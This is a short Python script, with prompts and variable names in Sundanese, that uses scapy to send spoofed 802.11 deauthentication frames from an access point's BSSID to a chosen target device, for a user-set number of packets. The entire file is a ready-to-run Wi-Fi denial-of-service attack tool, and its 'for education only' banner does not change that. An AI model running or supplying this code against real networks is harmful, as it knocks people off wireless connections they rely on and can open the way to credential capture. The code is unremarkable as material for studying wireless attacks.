from scapy.all import *
import sys

def gaskeun(alamat, goldengate, beungeut, itung):
    dot11 = Dot11(addr1=alamat, addr2=goldengate, addr3=goldengate)
    packet = RadioTap()/dot11/Dot11Deauth(reason=7)

    print(f"[*] Kla Nuju Dikirim {itung} paket deauthna ka {alamat} ti {goldengate}... ")
    


    sendp(packet, iface=beungeut, count=int(itung), inter=0.1, verbose=1 )



if __name__ == "__main__" :
    print("--- Deauth WIFI Simple With Python By Ryee4YOU FOR EDUCATON ONLY!!! THE RISK IS YOURS, I AM NOT RESPONSIBLE")

    beungeut = input("ASUPKEUN INTERFACE (CONTO: wlan0mon)")
    alamat_fisik = input("ASUPKEUN MAC ADDR WIFINA (BSSID)")
    jalmi = input ("ASUPKEUN MAC ADDR HP TATANGI (DEVICE TARGET)")
    ngitung = input ("ASUPKEUN JUMLAH PACKET DEAUTH NU BADE DI KIRIM (TONG KAMALINAAN!!!!)")




    gaskeun(jalmi,alamat_fisik,beungeut,ngitung)